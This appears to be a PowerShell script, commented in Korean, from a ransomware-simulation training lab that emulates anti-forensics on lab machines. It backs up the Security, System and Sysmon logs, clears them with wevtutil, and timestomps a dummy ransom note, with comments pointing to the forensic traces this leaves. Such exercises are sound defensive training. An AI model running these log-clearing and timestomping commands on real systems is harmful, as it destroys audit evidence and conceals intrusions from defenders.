# ============================================================
# 5단계 — 안티포렌식 모사 (A5-06, A5-07)
# ============================================================
# SKY-PC01 / SKY-DC01 에서 실행 (DA 권한)
#
# A5-06: 이벤트 로그 삭제 (wevtutil cl)
# A5-07: MFT 타임스톰핑 ($STANDARD_INFORMATION 시각 변경)
#
# ※ 반드시 공격 직전 EVTX를 별도 내보내 원본 보존 후 수행
#    (분석 대조용, 분석팀 열람은 분석 완료 후)
# ============================================================

param(
    [switch]$SkipLogClear,
    [switch]$SkipTimestomp
)

Write-Host "=============================================="
Write-Host " 5단계: 안티포렌식 모사"
Write-Host "=============================================="

# ── 사전 단계: EVTX 내보내기 (원본 보존) ──
$BackupDir = "C:\Users\Public\evtx-backup"
New-Item -ItemType Directory -Path $BackupDir -Force | Out-Null

$Logs = @("Security", "System", "Microsoft-Windows-Sysmon/Operational")
Write-Host ""
Write-Host "[사전] EVTX 내보내기..."
foreach ($Log in $Logs) {
    $SafeName = $Log -replace '[/\\]', '_'
    $ExportPath = Join-Path $BackupDir "$SafeName.evtx"
    wevtutil epl $Log $ExportPath 2>$null
    if (Test-Path $ExportPath) {
        Write-Host "  내보내기: $ExportPath"
    }
}

# ── A5-06: 이벤트 로그 삭제 ──
if (-not $SkipLogClear) {
    Write-Host ""
    Write-Host "[A5-06] 이벤트 로그 삭제..."
    Write-Host "  → Wazuh에는 이미 전송된 사본이 남음"
    foreach ($Log in $Logs) {
        wevtutil cl $Log
        Write-Host "  삭제: $Log"
    }
    Write-Host "  → Security 1102 / System 104 이벤트가 남는다"
} else {
    Write-Host "[A5-06] 스킵 (-SkipLogClear)"
}

# ── A5-07: MFT 타임스톰핑 ──
if (-not $SkipTimestomp) {
    Write-Host ""
    Write-Host "[A5-07] 타임스톰핑 (SI 시각 변경)..."
    # 더미 파일에 대해 CreationTime을 과거로 변경
    # → $MFT 분석 시 $STANDARD_INFORMATION ↔ $FILE_NAME 불일치 발생
    $Target = "C:\Users\Public\Documents\결산\README_SKYLOCK.txt"
    if (Test-Path $Target) {
        $FakeTime = Get-Date "2026-01-15 09:30:00"
        (Get-Item $Target).CreationTime = $FakeTime
        (Get-Item $Target).LastWriteTime = $FakeTime
        (Get-Item $Target).LastAccessTime = $FakeTime
        Write-Host "  대상: $Target"
        Write-Host "  변조: CreationTime → $FakeTime"
        Write-Host "  → MFTECmd로 SI Created < FN Created 확인 가능"
    } else {
        Write-Host "  [!] 대상 파일 없음: $Target"
        Write-Host "      03-skylock-ransom-sim.ps1을 먼저 실행하세요."
    }
} else {
    Write-Host "[A5-07] 스킵 (-SkipTimestomp)"
}

Write-Host ""
Write-Host "=============================================="
Write-Host " 안티포렌식 모사 완료"
Write-Host " EVTX 백업: $BackupDir"
Write-Host " Wazuh archives.json에 원본 사본 보존 확인"
Write-Host "=============================================="
